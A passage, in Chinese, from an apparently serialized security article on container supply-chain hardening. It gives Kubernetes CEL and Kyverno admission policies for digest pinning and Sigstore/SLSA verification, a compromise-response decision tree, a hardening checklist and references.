在 OCI 分发规范 v1.1 [[24]](https://github.com/opencontainers/distribution-spec/blob/main/spec.md) 中，`:v1.2` 或 `:latest` 只是可变指针，`@sha256:...` 才是内容寻址不可变摘要。若仅配验证准入而不改写摘要，验证通过后攻击者覆盖同名 `:v1.2` 标签，三天后新节点 HPA 扩容 `kubelet` 按原标签拉取时便会直接拉入未签名木马。必须在变更准入将标签原地改写锁定为 `@sha256` 摘要，并用原生 CEL（见 [`SEC-15`](./15-admission-webhook-resilience.md)）拦截裸 `:latest`：

```yaml
# 1. 原生 CEL ValidatingAdmissionPolicy：毫秒内直接拒绝对业务空间提交 :latest 或缺标签镜像
apiVersion: admissionregistration.k8s.io/v1
kind: ValidatingAdmissionPolicy
metadata:
  name: reject-mutable-latest-tag
spec:
  failurePolicy: Fail
  matchConstraints:
    resourceRules:
      - apiGroups: [""]
        apiVersions: ["v1"]
        operations: ["CREATE", "UPDATE"]
        resources: ["pods"]
  validations:
    - expression: >-
        object.spec.containers.all(c,
          c.image.contains('@sha256:') ||
          (c.image.contains(':') && !c.image.endsWith(':latest'))
        )
      message: "供应链红线：严禁使用裸 :latest 标签，必须提供明确版本或不可变 @sha256 摘要"
```

### 5.2 准入验签防自锁设计：本地已验摘要缓存、离线 Bundle 与系统命名空间豁免

验签准入控制器（Sigstore `policy-controller` 或 `Kyverno` [[25]](https://docs.sigstore.dev/policy-controller/overview/)）必须设 `failurePolicy: Fail` 才能真正拦住恶意镜像；但若每次扩容 Pod 都同步查远端镜像仓与公网 `Rekor`，一旦大促 HPA 从 `200` 扩至 `1,200` 副本时遭遇远端 `429` 限流或跨网抖动，扩容将全线卡死在 `FailedCreate`；若未豁免 `kube-system` 与验签器自身命名空间，节点驱逐重建还会引发集群死锁（见 [`SEC-15`](./15-admission-webhook-resilience.md)）。生产准入验签必须配齐四道韧性护栏 [[25]](https://docs.sigstore.dev/policy-controller/overview/)：

![准入验签强转摘要并加本地缓存防外部抖动阻断扩容](assets/16-supply-chain-slsa-sigstore/fig-08.svg)

1. **按 `@sha256` 摘要建本地验签缓存**：首次发布验签通过后，同摘要后续 HPA 扩容副本直接命中控制器内存缓存（如 Kyverno 的 `--imageVerifyCacheTTLDuration`，默认 `60m`），不再发外部请求；命中率与耗时随集群而异，建议以命中率 `> 99%`、耗时 `< 2 ms` 作为观测目标。
2. **OCI 离线 Bundle 验签（`0` 公网强依赖）**：将证书链与 `Rekor` `SET` 存入同地域私有镜像仓，准入端用本地 TUF 同步公钥离线核验 `SET`。
3. **收紧超时 `timeoutSeconds <= 3` 并至少 `3` 副本跨可用区反亲和部署**，防止慢查询耗尽 API Server 并发配额。
4. **显式豁免 `kube-system`、CNI 与验签器命名空间**，阻断冷启动自锁。

### 5.3 Kyverno `ClusterPolicy` 无密钥验签、摘要改写与 SLSA L3 联防清单

以下生产级策略在同一规则内串联完成了 “Sigstore 离线 Bundle 验签 + 自动改写锁定 `@sha256` 摘要 + SLSA Build L3 溯源源仓校验 + `60 min` 摘要缓存”：

```yaml
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: enforce-sigstore-keyless-and-slsa3
spec:
  validationFailureAction: Enforce
  background: true
  webhookTimeoutSeconds: 3          # 锁死 <= 3 s，防慢查询拖垮 API Server 队列
  failurePolicy: Fail               # 生产空间失败关闭，配合摘要缓存保扩容韧性
  rules:
    - name: verify-image-sig-and-provenance
      match:
        any:
          - resources:
              kinds: ["Pod"]
              namespaceSelector:
                matchExpressions:
                  - key: kubernetes.io/metadata.name
                    operator: NotIn
                    values: ["kube-system", "kyverno", "istio-system"]
      verifyImages:
        - imageReferences:
            - "registry.example.org/prod/*"
          mutateDigest: true        # 强制将可变标签改写为不可变 @sha256 摘要
          verifyDigest: true        # 最终落盘规格必须含不可变摘要
          useCache: true            # 命中已验 @sha256 缓存 < 2 ms 直接放行 HPA
          attestors:
            - entries:
                - keyless:
                    issuer: "https://token.actions.githubusercontent.com"
                    subjectRegExp: "^https://github\\.com/example-org/.+/\\.github/workflows/release\\.yml@refs/heads/main$"
                    rekor:
                      url: "https://rekor.sigstore.dev"
                      ignoreTlog: false   # 校验随镜像存储的离线 SET 时间戳
          attestations:
            - type: "https://slsa.dev/provenance/v1"
              attestors:
                - entries:
                    - keyless:
                        issuer: "https://token.actions.githubusercontent.com"
                        subjectRegExp: "^https://github\\.com/slsa-framework/slsa-github-generator/.+@refs/tags/v[0-9]+\\.[0-9]+\\.[0-9]+$"
              conditions:
                - all:
                    - key: "{{ buildDefinition.externalParameters.workflow.repository }}"
                      operator: Equals
                      value: "https://github.com/example-org/{{ images.containers.*.name }}"
```

### 5.4 供应链投毒与构建失陷 `15 min` 分级止血决策树

当收到威胁情报通告上游包投毒、CI Runner 异常外联告警或 Rekor 巡检发现未知证书签发时，按失陷层级在 `15 min` 内执行定界隔离：

![软件供应链投毒按影响面在 15 min 内分级止血](assets/16-supply-chain-slsa-sigstore/fig-09.svg)

- **场景一：上游开源依赖爆零日 CVE 或恶意版本投毒**：立即在 SBOM 图谱库按受污染 PURL 反查，结合 OpenVEX 在 `15 min` 内导出真实可达的生产工作负载清单；在私有制品网关拉黑毒包哈希，触发自动化重编流水线按金丝雀预算滚动替换，并在准入策略中拉黑旧镜像 `@sha256` 摘要防止回滚复发。
- **场景二：第三方 CI 插件劫持（如浮动 `@v4` 标签被改）或构建机密泄露**：第一时间冻结受影响仓库流水线，吊销失陷时间窗内曾挂载过的全部外部云令牌与推送凭据；将失陷窗口内产出的所有镜像视为不可信予以废弃，全仓工作流强制切换为 `40` 位 Commit SHA 锁死并清零长效静态 `PAT`。
- **场景三：内部构建控制面或 OIDC 签名身份失守**：通过 `rekor-cli` 检索透明日志审计轨，拉出失陷时段该身份签发的全部证书序列号与制品哈希清单；通过 TUF 紧急更新准入信任根（吊销失陷中间 CA 或拉黑对应证书指纹），并在离线洁净室构建集群从已审计历史 `40` 位源码 Commit 重新可复现编译上线。

---

## 第 6 章 · Runbook：软件供应链加固、准入验签与漏洞应急清单

- [ ] **GitHub Actions `40` 位完整 SHA 锁死门禁**：运行仓库扫描脚本确认 `.github/workflows/*.yml` 中 `100%` 外部 Action 引用均锁死 `40` 位十六进制 Commit SHA，浮动标签（`@v4`、`@main`）残留数为 `0`。
- [ ] **CI 默认令牌只读收敛与高危触发器清零**：确认所有工作流顶层显式声明 `permissions: contents: read`；审计全仓 `pull_request_target` 工作流，确保检出并执行外部 Fork 未审代码的配置数为 `0`。
- [ ] **包管理器防依赖混淆双锁检查**：确认 `pip` 构建脚本 `0` 处使用 `--extra-index-url`，全部语言包拉取唯一指向配置了内部前缀隔离规则的制品代理网关，且 `100%` 启用锁文件哈希强校验与 `--ignore-scripts`。
- [ ] **源码仓隐藏二进制与构建宏审计**：在代码合入 CI 增加二进制文件与构建配置宏（如 `.m4`、预编译 `.o`/`.so`/`.jar`）专项门禁，确认发布制品 `100%` 由受控平台直接从公开 Git Commit 编译，禁止人工本地打 Tarball 上传。
- [ ] **SLSA v1.0 Build L3 一次性隔离构建核验**：确认生产发布构建运行在用完即毁的隔离微虚机或 Rootless 一次性沙箱中（宿主机 `/var/run/docker.sock` 挂载数为 `0`），构建进程空间对溯源签名私钥 `0` 可见。
- [ ] **`slsa-verifier` 源仓与构建器四元组校验**：在制品晋级生产仓前强制执行 `slsa-verifier verify-image`，同时校验镜像 `@sha256`、`--builder-id`、`--source-uri` 与受保护主干分支，任一失配阻断晋级。
- [ ] **构建期全量 SBOM 签名挂载与 `15 min` 检索演练**：确认 `100%` 生产镜像随附签名的 CycloneDX `v1.6` 或 SPDX `v2.3` 附件并同步写入依赖图谱库；每季度随机抽选一个传递依赖实测全集群资产定位耗时 `<= 15 min`。
- [ ] **OpenVEX 可达性裁剪与暴露窗口复算**：对语言依赖启用符号级调用图分析（如 `govulncheck`）生成签名 OpenVEX 断言，将无效 CVE 工单压降 `>= 80%`；用 `python3 tools/arith.py vuln_mttr` 核算确保核心集群高危漏洞全量 MTTR `<= 6.00 h`、平均暴露窗口 `<= 4.00 h`。
- [ ] **Sigstore 无密钥签名与长效私钥清零**：确认生产流水线全面切换 OIDC + `Fulcio`（`10 min` 短期证书）+ `Rekor` 无密钥签名，CI 仓库静态代码签名私钥（PGP / 静态 `cosign.key`）存量清零为 `0`。
- [ ] **验签策略身份精确绑定审计**：核查全部 `cosign verify` 脚本与准入 `ClusterPolicy`，确认 `100%` 显式锁定 `issuer` 与精确到组织及发布工作流路径的 `subjectRegExp`，严禁出现通配符 `*` 裸验签。
- [ ] **裸 `:latest` 拦截与变更准入 `@sha256` 强制改写**：确认原生 CEL 策略对 `:latest` 拦截率 `100%`，且验签准入开启 `mutateDigest: true` + `verifyDigest: true`，线上业务 Pod 运行规格 `100%` 包含 `@sha256:` 不可变摘要。
- [ ] **准入验签缓存命中率与防自锁混沌演练**：确认验签控制器配置 `webhookTimeoutSeconds <= 3`、至少 `3` 副本反亲和部署且豁免 `kube-system` 与自身命名空间；观测本地已验摘要缓存命中率 `> 99%`（耗时 `< 2 ms`），并模拟断开公网 `Rekor` 验证存量服务 HPA 扩容 `100%` 正常放行。

---

## 延伸阅读

- 关于 `Fulcio` 短周期 X.509 证书链、RFC 6962 证书透明度（CT）Merkle 哈希树原理以及静态证书吊销风暴，回看 [`SEC-03｜内部 PKI 与吊销雪崩`](./03-pki-ca-revocation.md)；CI 工作流向云厂商与签名服务证明身份的 OIDC JWT 与 SPIFFE 工作负载联邦机制，详见 [`SEC-06｜认证协议与令牌风控`](./06-authn-oidc-token.md) 与 [`SEC-07｜零信任网络与工作负载身份`](./07-spiffe-zero-trust.md)。
- 一次性构建沙箱底层的 Linux Namespace、Capabilities 裁剪、Seccomp-BPF 以及运行时捕获异常编译子进程（如 `SUNSPOT` 式注入或 `/proc/$pid/mem` 窃密）的 LSM-BPF 钩子，参阅 [`SEC-10｜Linux 权限模型与最小特权`](./10-linux-dac-capabilities.md)、[`SEC-11｜强制访问控制与系统调用过滤`](./11-lsm-selinux-seccomp.md) 与 [`SEC-12｜eBPF 运行时入侵检测与阻断`](./12-ebpf-runtime-detection.md)。
- 准入控制器 `ValidatingAdmissionPolicy`（CEL）与 Webhook 串行链可用性乘积、API Server 请求积压饱和算术与死锁复盘，回看上一篇 [`SEC-15｜准入控制护栏与防死锁设计`](./15-admission-webhook-resilience.md)。
- 当制品安全上线后，应用边缘 WAF 规则自身的变更风险（正则回溯 ReDoS 打满 CPU 与灰度熔断）紧接下一篇 [`SEC-17｜应用边界防护与规则安全变更`](./17-waf-bot-edge-guardrails.md)；而针对 AI 大模型权重文件的供应链防毒（Pickle 反序列化远程执行与 `safetensors` 签名校验）将在 [`SEC-19｜模型供应链与权重防泄漏`](./19-model-supply-weight-security.md) 专题展开。

## 参考文献

[1] SLSA Community (OpenSSF). *SLSA Specification v1.0: Threats & Mitigations (Points A–H)* (2023) [https://slsa.dev/spec/v1.0/threats](https://slsa.dev/spec/v1.0/threats)
[2] Mandiant (FireEye). *Highly Evasive Attacker Leverages SolarWinds Supply Chain to Compromise Multiple Global Victims With SUNBURST Backdoor* (2020) [https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor)
[3] CrowdStrike Intelligence Team. *SUNSPOT: An Implant in the Build Process* (2021) [https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/](https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/)
[4] Codecov. *Bash Uploader Security Update* (2021-04-15，2021-04-29 更新) [https://about.codecov.io/security-update/](https://about.codecov.io/security-update/)
[5] Birsan, A. *Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies* (2021) [https://medium.com/@alex.birsan/dependency-confusion-how-i-hacked-into-apple-microsoft-and-dozens-of-other-companies-4eec69d20b82](https://medium.com/@alex.birsan/dependency-confusion-how-i-hacked-into-apple-microsoft-and-dozens-of-other-companies-4eec69d20b82)
[6] Freund, A. *oss-security: backdoor in upstream xz/liblzma leading to ssh server compromise (CVE-2024-3094)* (2024) [https://www.openwall.com/lists/oss-security/2024/03/29/4](https://www.openwall.com/lists/oss-security/2024/03/29/4)
[7] Cox, R. *Timeline of the xz open source attack* (2024) [https://research.swtch.com/xz-timeline](https://research.swtch.com/xz-timeline)
[8] StepSecurity Blog. *Harden-Runner Detection: tj-actions/changed-files Action is Compromised (CVE-2025-30066)* (2025) [https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised](https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised)
[9] GitHub Security Lab. *Keeping your GitHub Actions and workflows secure Part 1: Preventing pwn requests (pull_request_target)* (2021) [https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
[10] GitHub Docs. *Security hardening for GitHub Actions: Using third-party actions & OpenID Connect* (2024) [https://docs.github.com/en/actions/reference/security/secure-use](https://docs.github.com/en/actions/reference/security/secure-use)
[11] SLSA Community (OpenSSF). *Supply-chain Levels for Software Artifacts (SLSA) Specification v1.0: Build Track Levels* (2023) [https://slsa.dev/spec/v1.0/levels](https://slsa.dev/spec/v1.0/levels)
[12] SLSA Community (OpenSSF). *SLSA Provenance v1.0 Specification* (2023) [https://slsa.dev/spec/v1.0/provenance](https://slsa.dev/spec/v1.0/provenance)
[13] in-toto Project (CNCF). *in-toto Attestation Framework Specification v1.0 & DSSE Envelope* (2023) [https://github.com/in-toto/attestation/tree/main/spec/v1](https://github.com/in-toto/attestation/tree/main/spec/v1)
[14] SLSA Community. *slsa-github-generator & slsa-verifier: SLSA Level 3 Provenance Generation and Verification* (2024) [https://github.com/slsa-framework/slsa-verifier](https://github.com/slsa-framework/slsa-verifier)
[15] CISA & Cyber Safety Review Board (CSRB). *Review of the December 2021 Log4j Event (CVE-2021-44228)* (2022) [https://www.cisa.gov/resources-tools/resources/csrb-review-december-2021-log4j-event](https://www.cisa.gov/resources-tools/resources/csrb-review-december-2021-log4j-event)
[16] NTIA. *The Minimum Elements For a Software Bill of Materials (SBOM)* (2021) [https://www.ntia.gov/report/2021/minimum-elements-software-bill-materials-sbom](https://www.ntia.gov/report/2021/minimum-elements-software-bill-materials-sbom)
[17] OWASP Foundation / Ecma International. *CycloneDX v1.6 Specification (ECMA-424)* (2024) [https://cyclonedx.org/specification/overview/](https://cyclonedx.org/specification/overview/)
[18] Linux Foundation. *The Software Package Data Exchange (SPDX) Specification v2.3* (2022；ISO/IEC 5962:2021 对应 v2.2.1) [https://spdx.github.io/spdx-spec/v2.3/](https://spdx.github.io/spdx-spec/v2.3/)
[19] OpenVEX Project. *OpenVEX Specification* (2023) [https://github.com/openvex/spec](https://github.com/openvex/spec)
[20] Newman, Z., Meyers, J. S., & Torres-Arias, S. *Sigstore: Software Signing for Everybody* (ACM CCS, 2022) [https://dl.acm.org/doi/10.1145/3548606.3560596](https://dl.acm.org/doi/10.1145/3548606.3560596)
[21] Sigstore Documentation (OpenSSF). *Cosign Signing Overview* (2025) [https://docs.sigstore.dev/cosign/signing/overview/](https://docs.sigstore.dev/cosign/signing/overview/)
[22] Laurie, B., Langley, A., & Kasper, E. *RFC 6962: Certificate Transparency & Merkle Hash Trees* (2013) [https://datatracker.ietf.org/doc/html/rfc6962](https://datatracker.ietf.org/doc/html/rfc6962)
[23] The Update Framework (TUF, CNCF). *TUF Specification: Compromise-Resilient Trust Root Distribution* (2024) [https://theupdateframework.github.io/specification/latest/](https://theupdateframework.github.io/specification/latest/)
[24] OpenContainers Initiative (OCI). *OCI Distribution & Image Specification v1.1: Content-Addressable Digests and Referrers API* (2024) [https://github.com/opencontainers/distribution-spec/blob/main/spec.md](https://github.com/opencontainers/distribution-spec/blob/main/spec.md)
[25] Sigstore Project / Kyverno. *Kubernetes Admission Image Verification: policy-controller & Kyverno VerifyImages* (2024) [https://docs.sigstore.dev/policy-controller/overview/](https://docs.sigstore.dev/policy-controller/overview/)
[26] SolarWinds Corporation. *Form 8-K Current Report* (2020-12-14) [https://www.sec.gov/Archives/edgar/data/1739942/000162828020017451/swi-20201214.htm](https://www.sec.gov/Archives/edgar/data/1739942/000162828020017451/swi-20201214.htm)
[27] HashiCorp. *HCSEC-2021-12: Codecov Security Event and HashiCorp GPG Key Exposure* (2021-04-22) [https://discuss.hashicorp.com/t/hcsec-2021-12-codecov-security-event-and-hashicorp-gpg-key-exposure/23512](https://discuss.hashicorp.com/t/hcsec-2021-12-codecov-security-event-and-hashicorp-gpg-key-exposure/23512)
[28] Sigstore Documentation (OpenSSF). *Timestamps* (2025) [https://docs.sigstore.dev/cosign/verifying/timestamps/](https://docs.sigstore.dev/cosign/verifying/timestamps/)

---

上一篇：[SEC-15｜云原生与供应链｜准入控制护栏与防死锁设计：CEL 原生准入、Kyverno/Gatekeeper failurePolicy 抉择与集群自锁复盘](./15-admission-webhook-resilience.md) · [目录](./README.md) · 下一篇：[SEC-17｜云原生与供应链｜应用边界防护与规则安全变更：WAF 正则回溯（ReDoS）打满 CPU、令牌桶限流、机器人对抗与规则灰度熔断](./17-waf-bot-edge-guardrails.md)
